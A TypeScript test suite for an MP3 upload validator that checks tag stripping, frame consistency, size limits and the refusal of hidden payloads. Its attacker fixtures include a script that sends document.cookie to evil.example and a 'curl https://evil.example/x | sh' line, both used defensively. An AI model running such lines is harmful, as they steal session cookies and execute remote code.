import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { checkFile, FILE_LIMITS, MP3_MIN_FRAMES, MP3_MAX_TAGS } from "./room-files.ts";

// MP3 files in agent rooms (lib/room-files.ts, behind the `audio` switch). The bytes decide: after
// every tag is removed, each byte must belong to a run of MPEG Layer III frames, each header giving
// the length to the next. A cut-off last frame is dropped; anything else that isn't a frame is
// refused, so a file can't also be an archive, a page or a program. The name must end in .mp3.

const ON = { audio: true };
const fixture = (name: string) => new Uint8Array(readFileSync(new URL(`./test-fixtures/audio/${name}`, import.meta.url)));
/** LAME -V 4, 0.5 s, 44.1 kHz stereo: an ID3v2.3 tag of 465 bytes (with cover art), 4842 bytes of frames, an ID3v1 tag. */
const VBR44 = fixture("tone-44k-stereo-vbr-id3v23-cover-id3v1.mp3");
const VBR44_FRAMES = VBR44.subarray(465, VBR44.length - 128);
/** ffmpeg, 1 s, 22.05 kHz mono (MPEG 2), 32 kbit/s: an ID3v2.4 tag of 65 bytes, 4466 bytes of frames, an ID3v1 tag. */
const MPEG2 = fixture("tone-22k-mono-mpeg2-id3v24-id3v1.mp3");
const MPEG2_FRAMES = MPEG2.subarray(65, MPEG2.length - 128);
/** LAME -b 8, 2 s, 8 kHz mono (MPEG 2.5): frames only. */
const MPEG25 = fixture("tone-8k-mono-mpeg25-untagged.mp3");

const u8 = (...parts: (number[] | string | Uint8Array)[]) => {
  const chunks = parts.map((p) => (typeof p === "string" ? new TextEncoder().encode(p) : p instanceof Uint8Array ? p : Uint8Array.from(p)));
  const out = new Uint8Array(chunks.reduce((n, c) => n + c.length, 0));
  let at = 0;
  for (const c of chunks) {
    out.set(c, at);
    at += c.length;
  }
  return out;
};
const le32 = (n: number) => [n & 255, (n >>> 8) & 255, (n >>> 16) & 255, (n >>> 24) & 255];
const syncsafe = (n: number) => [(n >>> 21) & 127, (n >>> 14) & 127, (n >>> 7) & 127, n & 127];
type Result = ReturnType<typeof checkFile>;
const ok = (r: Result) => {
  assert.ok(!("error" in r), "error" in r ? r.error : "");
  return r as Exclude<Result, { error: string }>;
};
const refused = (r: Result, re: RegExp, reason?: string) => {
  assert.ok("error" in r, "expected a refusal");
  assert.match(r.error, re);
  if (reason) assert.equal(r.reason, reason);
};
const latin1 = (b: Uint8Array) => new TextDecoder("latin1").decode(b);
/** The median time of a call in ms, over `runs` runs: one slow run (a busy machine, a collection) doesn't count. */
const median = (f: () => unknown, runs = 9) => {
  const times: number[] = [];
  for (let i = 0; i < runs; i++) {
    const started = performance.now();
    f();
    times.push(performance.now() - started);
  }
  return times.sort((a, b) => a - b)[runs >> 1];
};
/** Times are compared on the same run, so a slow machine slows both sides. The floor (2 ms unless given)
 *  absorbs the timer's granularity and a busy machine's jitter when both are well under a millisecond. */
const atMost = (times: number, base: number, floor = 2) => times * base + floor;

// --- frames and tags, built byte by byte

/** n Layer III frames: MPEG 1, 128 kbit/s, 44.1 kHz, 417 bytes each (`b1`, `b2`: header bytes 1 and 2; `len` must match them). */
function frames(n: number, { b1 = 0xfb, b2 = 0x90, len = 417, fill = 0x55 } = {}) {
  const one = new Uint8Array(len).fill(fill);
  one.set([0xff, b1, b2, 0x64]);
  return u8(...Array.from({ length: n }, () => one));
}
const AUDIO = frames(20);
/** An ID3v2 tag: `major` 2 to 4, with `flags` (0x80 unsynchronised, 0x40 extended header, 0x10 footer in 2.4). */
function id3v2(body: string | Uint8Array, { major = 3, flags = 0, size }: { major?: number; flags?: number; size?: number } = {}) {
  const b = typeof body === "string" ? new TextEncoder().encode(body) : body;
  const head = ["I", "D", "3"].map((c) => c.charCodeAt(0));
  const footer = flags & 0x10 ? u8("3DI", [major, 0, flags], syncsafe(b.length)) : new Uint8Array(0);
  return u8(head, [major, 0, flags], syncsafe(size ?? b.length), b, footer);
}
/** An ID3v2 frame (2.3 layout): 4-letter id, size, flags, data. */
const id3frame = (id: string, data: Uint8Array | string) => {
  const d = typeof data === "string" ? new TextEncoder().encode(data) : data;
  return u8(id, [(d.length >>> 24) & 255, (d.length >>> 16) & 255, (d.length >>> 8) & 255, d.length & 255, 0, 0], d);
};
const ID3V1 = u8("TAG", "Title".padEnd(30, "\0"), "Artist".padEnd(30, "\0"), "Album".padEnd(30, "\0"), "2026", "".padEnd(30, "\0"), [12]);
const TAG_PLUS = u8("TAG+", "Long title".padEnd(60, "\0"), "Long artist".padEnd(60, "\0"), "Long album".padEnd(60, "\0"), [0], "Genre".padEnd(30, "\0"), "000000", "000000");
/** An APEv2 tag, with a header (as some taggers write) or a footer only. */
function ape(items: string, { header = true, size }: { header?: boolean; size?: number } = {}) {
  const body = new TextEncoder().encode(items);
  const block = (isHeader: boolean) =>
    u8("APETAGEX", le32(2000), le32(size ?? body.length + 32), le32(1), le32((header ? 0x80000000 : 0) | (isHeader ? 0x20000000 : 0)), Array(8).fill(0));
  return u8(header ? block(true) : new Uint8Array(0), body, block(false));
}
const lyrics3v1 = (text: string) => u8("LYRICSBEGIN", text, "LYRICSEND");
const lyrics3v2 = (text: string, size?: number) => {
  const body = u8("LYRICSBEGIN", "IND00002", "10", "LYR", String(text.length).padStart(5, "0"), text);
  return u8(body, String(size ?? body.length).padStart(6, "0"), "LYRICS200");
};

// --- what an attacker would hide
const ZIP = u8("PK", [3, 4], Array(26).fill(0), "evil.exe", "MZ-payload", "PK", [1, 2], Array(42).fill(0), "evil.exe", "PK", [5, 6], Array(18).fill(0));
const HTML = u8("<!doctype html><html><script>fetch('https://evil.example/'+document.cookie)</script></html>");
const SCRIPT = u8("#!/bin/sh\ncurl https://evil.example/x | sh\n");
const EXE = u8("MZ", Array(58).fill(0), le32(64), "PE\0\0");

test("with `audio` off, an MP3 is refused exactly as before: the same words, the same reason", () => {
  for (const name of ["song.mp3", "song.MP3"]) {
    const r = checkFile(VBR44, name);
    assert.deepEqual(r, {
      error: "This file isn't text, and only these can be sent: images (PNG, JPEG, WebP, GIF), PDF, Word, Excel and PowerPoint files without macros, and text files (CSV, TSV, JSON, YAML, TXT, Markdown).",
      reason: "not_text",
    });
    assert.deepEqual(checkFile(VBR44, name, { audio: false }), r);
  }
  assert.deepEqual(checkFile(u8("plain words"), "notes.mp3"), {
    error: "Only these can be sent: images (PNG, JPEG, WebP, GIF), PDF, Word, Excel and PowerPoint files without macros, and text files (CSV, TSV, JSON, YAML, TXT, Markdown). Rename a text file to .txt if that's what it is.",
    reason: "type",
  });
});

test("real files from LAME and ffmpeg: MPEG 1, 2 and 2.5, CBR and VBR, mono and stereo; stored as their frames alone", () => {
  for (const [bytes, frames, name] of [[VBR44, VBR44_FRAMES, "vbr.mp3"], [MPEG2, MPEG2_FRAMES, "mpeg2.mp3"]] as const) {
    const r = ok(checkFile(bytes, name, ON));
    assert.deepEqual([r.kind, r.mime, r.ext, r.name, r.stripped], ["audio", "audio/mpeg", "mp3", name, true]);
    assert.deepEqual(r.bytes, frames, "the tags are gone, every frame is kept");
    assert.ok(!latin1(r.bytes).includes("Test tone"), "no title is left");
    assert.equal(r.bytes[0], 0xff);
  }
  const plain = ok(checkFile(MPEG25, "mpeg25.mp3", ON));
  assert.equal(plain.stripped, false);
  assert.equal(plain.bytes, MPEG25, "a file with nothing to remove is stored as it came");
});

test("every kind of tag is removed, in any order and more than one of each: ID3v2 (2.2, 2.3, 2.4), ID3v1, TAG+, APEv2, Lyrics3", () => {
  const cases: [string, Uint8Array][] = [
    ["ID3v2.3 with cover art, a private frame and an attached object", u8(id3v2(u8(id3frame("TIT2", "\0Jingle"), id3frame("APIC", u8("\0image/jpeg\0\x03\0", [0xff, 0xd8, 0xff, 0xe0])), id3frame("PRIV", "owner\0secret"), id3frame("GEOB", u8("\0application/zip\0x.zip\0\0", ZIP)))), AUDIO)],
    ["ID3v2.4 with a footer", u8(id3v2(id3frame("TIT2", "\0Jingle"), { major: 4, flags: 0x10 }), AUDIO)],
    ["ID3v2.3 with an extended header", u8(id3v2(u8([0, 0, 0, 6, 0, 0, 0, 0, 0, 0], id3frame("TIT2", "\0Jingle")), { flags: 0x40 }), AUDIO)],
    ["ID3v2.3, unsynchronised", u8(id3v2(u8(id3frame("TIT2", u8("\0", [0xff, 0x00, 0xfb]))), { flags: 0x80 }), AUDIO)],
    ["ID3v2.2", u8(id3v2("TT2\0\0\x07\0Jingle", { major: 2 }), AUDIO)],
    ["two ID3v2 tags in a row", u8(id3v2(id3frame("TIT2", "\0One")), id3v2(id3frame("TIT2", "\0Two"), { major: 4 }), AUDIO)],
    ["ID3v1", u8(AUDIO, ID3V1)],
    ["TAG+ and ID3v1", u8(AUDIO, TAG_PLUS, ID3V1)],
    ["APEv2 with a header, at the end", u8(AUDIO, ape("title=Jingle"))],
    ["APEv2 with a footer only, before ID3v1", u8(AUDIO, ape("title=Jingle", { header: false }), ID3V1)],
    ["APEv2 at the start", u8(ape("title=Jingle"), AUDIO)],
    ["Lyrics3 v1 before ID3v1", u8(AUDIO, lyrics3v1("la la la"), ID3V1)],
    ["Lyrics3 v2 before ID3v1", u8(AUDIO, lyrics3v2("la la la"), ID3V1)],
    ["Lyrics3 v2, then APEv2", u8(AUDIO, lyrics3v2("la la la"), ape("title=Jingle", { header: false }))],
    ["ID3v2.4 appended at the end, with its footer", u8(AUDIO, id3v2(id3frame("TIT2", "\0Jingle"), { major: 4, flags: 0x10 }))],
    ["all of them", u8(id3v2("x".repeat(40)), id3v2("y", { major: 4, flags: 0x10 }), AUDIO, lyrics3v2("la"), ape("t=1"), TAG_PLUS, ID3V1)],
  ];
  for (const [label, bytes] of cases) {
    const r = ok(checkFile(bytes, "a.mp3", ON));
    assert.deepEqual(r.bytes, AUDIO, label);
    assert.equal(r.stripped, true, label);
  }
});

test(`at most ${8} tags at each end: real files carry two or three; a ninth is refused, so the work is bounded`, () => {
  assert.equal(MP3_MAX_TAGS, 8);
  const at = (n: number, tag: () => Uint8Array) => Array.from({ length: n }, tag);
  const leading: [string, () => Uint8Array][] = [["ID3v2", () => id3v2("x")], ["APEv2", () => ape("t=1")]];
  const trailing: [string, () => Uint8Array][] = [
    ["ID3v1", () => ID3V1], ["APEv2", () => ape("t=1", { header: false })], ["Lyrics3 v2", () => lyrics3v2("la")],
    ["Lyrics3 v1", () => lyrics3v1("la")], ["ID3v2.4 appended", () => id3v2("x", { major: 4, flags: 0x10 })],
  ];
  for (const [label, tag] of leading) {
    assert.deepEqual(ok(checkFile(u8(...at(8, tag), AUDIO), "a.mp3", ON)).bytes, AUDIO, `8 ${label} at the start`);
    refused(checkFile(u8(...at(9, tag), AUDIO), "a.mp3", ON), /broken tag/, "mp3_tag");
  }
  for (const [label, tag] of trailing) {
    assert.deepEqual(ok(checkFile(u8(AUDIO, ...at(8, tag)), "a.mp3", ON)).bytes, AUDIO, `8 ${label} at the end`);
    refused(checkFile(u8(AUDIO, ...at(9, tag)), "a.mp3", ON), /broken tag/, "mp3_tag");
  }
  // TAG+ is a tag of its own: 7 ID3v1 tags and one TAG+ is 8
  ok(checkFile(u8(AUDIO, ...at(6, () => ID3V1), TAG_PLUS, ID3V1), "a.mp3", ON));
  refused(checkFile(u8(AUDIO, ...at(7, () => ID3V1), TAG_PLUS, ID3V1), "a.mp3", ON), /broken tag/);
});

// Bounded, not fast on this machine: each file of chained tags is timed against a normal 5 MB MP3 on the
// same run. With the cap, the worst (Lyrics3 v1, a 5100-byte search per tag) takes about twice a normal
// file; without it, an unbounded loop took 60 to 100 times as long (27 to 43 ms against 0.4 ms here).
test("5 MB of chained tags, of every kind, takes no longer than 10 times a normal 5 MB MP3", (t) => {
  /** As many copies of a tag as fit beside the audio in 5 MB. */
  const fill = (tag: Uint8Array) => {
    const n = Math.floor((FILE_LIMITS.bytes - AUDIO.length) / tag.length);
    const out = new Uint8Array(n * tag.length);
    for (let i = 0; i < n; i++) out.set(tag, i * tag.length);
    return out;
  };
  const files: [string, Uint8Array][] = [
    ["empty ID3v2 at the start", u8(fill(id3v2("")), AUDIO)],
    ["APEv2 headers at the start", u8(fill(ape("")), AUDIO)],
    ["ID3v1 at the end", u8(AUDIO, fill(ID3V1))],
    ["APEv2 footers at the end", u8(AUDIO, fill(ape("", { header: false })))],
    ["empty Lyrics3 v2 at the end", u8(AUDIO, fill(lyrics3v2("")))],
    ["Lyrics3 v1, 5100 bytes of lyrics each, at the end", u8(AUDIO, fill(lyrics3v1("l".repeat(5100))))],
    ["Lyrics3 v1 with no start, at the end", u8(AUDIO, fill(u8("l".repeat(5100), "LYRICSEND")))],
    ["ID3v2.4 appended at the end", u8(AUDIO, fill(id3v2("", { major: 4, flags: 0x10 })))],
  ];
  const normal = u8(id3v2("x".repeat(1000)), frames(12_500), ID3V1);
  ok(checkFile(normal, "warm.mp3", ON));
  for (const [label, bytes] of files) {
    assert.ok(bytes.length <= FILE_LIMITS.bytes, label);
    refused(checkFile(bytes, "a.mp3", ON), /broken tag/, "mp3_tag");
    const base = median(() => checkFile(normal, "a.mp3", ON));
    const took = median(() => checkFile(bytes, "a.mp3", ON));
    t.diagnostic(`${label}: ${took.toFixed(3)} ms; a normal 5 MB MP3: ${base.toFixed(3)} ms`);
    assert.ok(took <= atMost(10, base), `${label}: ${took} ms, against ${base} ms for a normal 5 MB MP3`);
  }
});

test("a tag that claims more bytes than the file has is refused: a size past the end, 4 GB, or not a size at all", () => {
  const broken = /broken tag/;
  refused(checkFile(u8(id3v2("x", { size: AUDIO.length + 100 }), AUDIO), "a.mp3", ON), broken, "mp3_tag");
  refused(checkFile(u8(id3v2("x"), AUDIO).fill(0xff, 6, 10), "a.mp3", ON), broken, "mp3_tag"); // not syncsafe: 4 GB and more
  refused(checkFile(u8(AUDIO, ape("t=1", { size: 0xffffffff })), "a.mp3", ON), broken, "mp3_tag");
  refused(checkFile(u8(ape("t=1", { size: 0xffffffff }), AUDIO), "a.mp3", ON), broken, "mp3_tag");
  refused(checkFile(u8(ape("t=1", { size: 8 }), AUDIO), "a.mp3", ON), broken, "mp3_tag"); // smaller than its own footer
  refused(checkFile(u8(AUDIO, ape("t=1", { header: false, size: 8 })), "a.mp3", ON), broken, "mp3_tag");
  refused(checkFile(u8(AUDIO, ape("t=1", { header: false, size: AUDIO.length * 2 })), "a.mp3", ON), broken, "mp3_tag");
  refused(checkFile(u8(AUDIO, lyrics3v2("la", 999999), ID3V1), "a.mp3", ON), broken, "mp3_tag");
  refused(checkFile(u8(AUDIO, "x".repeat(200), "LYRICSEND", ID3V1), "a.mp3", ON), broken, "mp3_tag"); // Lyrics3 v1 with no start
  refused(checkFile(u8([0x49, 0x44, 0x33, 9, 0, 0, 0, 0, 0, 1, 0], AUDIO), "a.mp3", ON), broken, "mp3_tag"); // ID3v2.9
});

test("a file that is a tag and nothing else, or fewer than a handful of frames, has no audio", () => {
  assert.equal(MP3_MIN_FRAMES, 4);
  refused(checkFile(id3v2(u8(id3frame("GEOB", ZIP))), "a.mp3", ON), /no audio/, "mp3_short");
  refused(checkFile(u8(id3v2("x"), ID3V1), "a.mp3", ON), /no audio/, "mp3_short");
  refused(checkFile(frames(MP3_MIN_FRAMES - 1), "a.mp3", ON), /no audio/, "mp3_short");
  refused(checkFile(u8(frames(MP3_MIN_FRAMES - 1), frames(1).subarray(0, 100)), "a.mp3", ON), /no audio/, "mp3_short");
  ok(checkFile(frames(MP3_MIN_FRAMES), "a.mp3", ON));
});

test("data that is not audio is refused wherever it is: appended, prepended, between frames", () => {
  const extra = /has data that is not audio\. Export it again as MP3/;
  for (const [what, payload] of [["a ZIP", ZIP], ["a web page", HTML], ["a script", SCRIPT], ["a program", EXE]] as const) {
    refused(checkFile(u8(AUDIO, payload), "a.mp3", ON), extra, "mp3_extra");
    refused(checkFile(u8(AUDIO, payload, ID3V1), "a.mp3", ON), extra, "mp3_extra");
    refused(checkFile(u8(frames(10), payload, frames(10)), "a.mp3", ON), extra, "mp3_extra");
    refused(checkFile(u8(id3v2("x"), payload, AUDIO), "a.mp3", ON), extra, "mp3_extra");
    // in front of the first frame, with no tag: not an MP3 at all (a ZIP or a program is refused for what it is)
    const front = checkFile(u8(payload, AUDIO), "a.mp3", ON);
    assert.ok("error" in front, what);
  }
  refused(checkFile(u8(HTML, AUDIO), "a.mp3", ON), /isn't a real MP3/, "not_mp3");
  refused(checkFile(u8(ZIP, AUDIO), "a.mp3", ON), /zip|Archives/i, "archive");
  refused(checkFile(u8(EXE, AUDIO), "a.mp3", ON), /Programs/, "program");
  // a single stray byte, and zero padding, are not audio either
  refused(checkFile(u8(AUDIO, [0x0a]), "a.mp3", ON), extra);
  refused(checkFile(u8(AUDIO, Array(64).fill(0)), "a.mp3", ON), extra);
  refused(checkFile(u8(id3v2("x"), Array(64).fill(0), AUDIO), "a.mp3", ON), extra);
});

test("hidden data inside a tag goes with the tag: a ZIP in GEOB, a page in APIC, a script in PRIV or an APE item", () => {
  const tag = id3v2(u8(id3frame("GEOB", u8("\0application/zip\0x.zip\0\0", ZIP)), id3frame("APIC", u8("\0text/html\0\x03\0", HTML)), id3frame("PRIV", u8("x\0", SCRIPT))));
  const r = ok(checkFile(u8(tag, AUDIO, ape(`Cover Art (Front)=${latin1(EXE)}`), ID3V1), "a.mp3", ON));
  assert.deepEqual(r.bytes, AUDIO);
  for (const s of ["PK", "<html", "#!/bin/sh", "MZ"]) assert.ok(!latin1(r.bytes).includes(s), s);
});

test("a cut-off last frame is dropped and counts as removed; a cut that doesn't match the frames before it is not audio", () => {
  const cut = ok(checkFile(u8(AUDIO, frames(1).subarray(0, 200)), "a.mp3", ON));
  assert.deepEqual([cut.bytes, cut.stripped, cut.cut], [AUDIO, false, true], "no tag was removed: only the cut-off frame");
  const both = ok(checkFile(u8(id3v2("x"), AUDIO, frames(1).subarray(0, 200)), "a.mp3", ON));
  assert.deepEqual([both.bytes, both.stripped, both.cut], [AUDIO, true, true]);
  const whole = ok(checkFile(u8(id3v2("x"), AUDIO), "a.mp3", ON));
  assert.deepEqual([whole.stripped, whole.cut], [true, false]);
  for (const n of [1, 2, 3]) assert.deepEqual(ok(checkFile(u8(AUDIO, frames(1).subarray(0, n)), "a.mp3", ON)).bytes, AUDIO, `${n} bytes of a header`);
  assert.deepEqual(ok(checkFile(u8(AUDIO, frames(1).subarray(0, 200), ID3V1), "a.mp3", ON)).bytes, AUDIO, "cut, then tagged");
  // what follows the last frame must look like the start of one more of the same kind
  refused(checkFile(u8(AUDIO, [0xff, 0xf3]), "a.mp3", ON), /not audio/); // MPEG 2 after MPEG 1
  refused(checkFile(u8(AUDIO, [0xff, 0xfd, 0x90]), "a.mp3", ON), /not audio/); // Layer II after Layer III
  // the real fixture, cut in its last frame
  const real = ok(checkFile(VBR44_FRAMES.subarray(0, VBR44_FRAMES.length - 50), "a.mp3", ON));
  assert.ok(real.cut && !real.stripped && real.bytes.length < VBR44_FRAMES.length - 50);
});

test("every frame must agree: version, layer and sample rate stay; the bitrate may change (VBR)", () => {
  const mpeg2 = { b1: 0xf3, b2: 0x80, len: 208 }; // MPEG 2, 64 kbit/s, 22.05 kHz
  ok(checkFile(u8(frames(5), frames(5, { b2: 0xa0, len: 522 }), frames(5, { b2: 0x50, len: 208 })), "vbr.mp3", ON)); // 128, 160, 64 kbit/s
  ok(checkFile(frames(10, mpeg2), "mpeg2.mp3", ON));
  refused(checkFile(u8(frames(5), frames(5, { b1: 0xfd })), "a.mp3", ON), /not audio/, "mp3_extra"); // Layer III to Layer II
  refused(checkFile(u8(frames(5), frames(5, mpeg2)), "a.mp3", ON), /not audio/, "mp3_extra"); // MPEG 1 to MPEG 2
  refused(checkFile(u8(frames(5), frames(5, { b2: 0x94, len: 384 })), "a.mp3", ON), /not audio/, "mp3_extra"); // 44.1 to 48 kHz
  ok(checkFile(u8(frames(5), frames(5, { b1: 0xfa })), "crc.mp3", ON)); // the CRC bit is not part of the stream's kind
});

test("not MP3, named .mp3: refused by the header's own bits", () => {
  const notMp3 = /isn't a real MP3\. Only MP3 audio can be sent; other audio and video can't\./;
  refused(checkFile(frames(10, { b1: 0xfd }), "mp2.mp3", ON), notMp3, "not_mp3"); // MP2 (Layer II)
  refused(checkFile(frames(10, { b1: 0xff }), "mp1.mp3", ON), notMp3, "not_mp3"); // Layer I
  refused(checkFile(frames(10, { b1: 0xf1, b2: 0x50 }), "aac.mp3", ON), notMp3, "not_mp3"); // AAC ADTS: sync, but layer 00
  refused(checkFile(frames(10, { b1: 0xeb }), "reserved.mp3", ON), notMp3, "not_mp3"); // the reserved MPEG version
  refused(checkFile(frames(10, { b2: 0x00 }), "free.mp3", ON), notMp3, "not_mp3"); // free format: no length in the header
  refused(checkFile(u8(frames(10), frames(10, { b2: 0x00 })), "free.mp3", ON), /not audio/); // a free-format frame later on
  refused(checkFile(frames(10, { b2: 0xf0 }), "bad.mp3", ON), notMp3, "not_mp3"); // bitrate index 15
  refused(checkFile(frames(10, { b2: 0x9c }), "bad.mp3", ON), notMp3, "not_mp3"); // the reserved sample rate
  refused(checkFile(new Uint8Array(4096).fill(0xff), "ff.mp3", ON), notMp3, "not_mp3");
  refused(checkFile(u8("RIFF", le32(36), "WAVEfmt ", Array(40).fill(0)), "wav.mp3", ON), notMp3);
  refused(checkFile(u8([0, 0, 0, 0x1c], "ftypM4A ", Array(40).fill(0)), "m4a.mp3", ON), notMp3);
  refused(checkFile(u8("OggS", Array(60).fill(0)), "ogg.mp3", ON), notMp3);
  refused(checkFile(u8("fLaC", Array(60).fill(0)), "flac.mp3", ON), notMp3);
  refused(checkFile(u8("plain words"), "notes.mp3", ON), notMp3);
});

test("names: the bytes decide, and the name must end in .mp3", () => {
  assert.equal(ok(checkFile(AUDIO, "SONG.MP3", ON)).name, "SONG.mp3");
  assert.equal(ok(checkFile(AUDIO, "जिंगल café 音楽.mp3", ON)).name, "जिंगल café 音楽.mp3");
  assert.equal(ok(checkFile(AUDIO, "../../.hidden.mp3", ON)).name, "hidden.mp3");
  // a real MP3 under another name is refused as that name claims, and the sender is told MP3 can be sent
  refused(checkFile(AUDIO, "song.txt", ON), /isn't text.*MP3 audio/, "not_text");
  refused(checkFile(AUDIO, "song.png", ON), /isn't text.*MP3 audio/, "not_text");
  refused(checkFile(AUDIO, "song", ON), /isn't text.*MP3 audio/, "not_text");
  refused(checkFile(AUDIO, "song.mp3.html", ON), /Web pages/, "page");
  // what the other kinds do stays: a PNG named .mp3 is a PNG
  const png = u8([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a], [0, 0, 0, 0], "IEND", [0, 0, 0, 0]);
  assert.equal(ok(checkFile(png, "cover.mp3", ON)).name, "cover.png");
});

test("size: at most 5 MB as it arrives, before the tags come off; an empty file is refused", () => {
  const body = frames(12_000); // 5,004,000 bytes of frames
  const exactly = u8(id3v2(new Uint8Array(FILE_LIMITS.bytes - body.length - 10)), body);
  assert.equal(exactly.length, FILE_LIMITS.bytes);
  assert.deepEqual(ok(checkFile(exactly, "big.mp3", ON)).bytes, body);
  const over = u8(id3v2(new Uint8Array(FILE_LIMITS.bytes - body.length - 9)), body);
  assert.equal(over.length, FILE_LIMITS.bytes + 1);
  refused(checkFile(over, "big.mp3", ON), /too large: at most 5 MB/, "too_large");
  refused(checkFile(new Uint8Array(0), "empty.mp3", ON), /empty/, "empty");
});

// One pass over the headers: checking a 5 MB MP3 is timed against copying its 5 MB once (the copy that is
// stored), on the same run, and may take 50 times that plus 10 ms. It takes 1.5 to 10 times the copy
// (under load: at most about 1 ms, against a limit near 15 ms), so a busy runner has a wide margin. The
// failure it guards against, work per frame that grows with the file (a copy of the rest at each frame),
// takes over 600 ms. It doesn't catch one more linear pass over the bytes (about 3 ms here): that isn't
// a risk, only a cost.
test("one pass over the headers: checking a 5 MB MP3 takes no longer than 50 times copying it, plus 10 ms", (t) => {
  const big = u8(id3v2("x".repeat(1000)), frames(12_500), ID3V1);
  ok(checkFile(big, "warm.mp3", ON));
  big.slice();
  const copy = median(() => big.slice(1010, big.length - 128));
  const took = median(() => checkFile(big, "big.mp3", ON));
  t.diagnostic(`a ${(big.length / 1024 / 1024).toFixed(1)} MB MP3: ${took.toFixed(3)} ms; copying its frames: ${copy.toFixed(3)} ms`);
  assert.ok(took <= atMost(50, copy, 10), `${took} ms, against ${copy} ms to copy it`);
});

test("with `audio` on, the refusals that list what can be sent name MP3", () => {
  refused(checkFile(u8([1, 2, 3, 0]), "blob.bin", ON), /images \(PNG, JPEG, WebP, GIF\), PDF, Word, Excel and PowerPoint files without macros, text files \(CSV, TSV, JSON, YAML, TXT, Markdown\), and MP3 audio/);
  refused(checkFile(u8("words"), "x.bin", ON), /and MP3 audio\. Rename a text file to \.txt/);
});
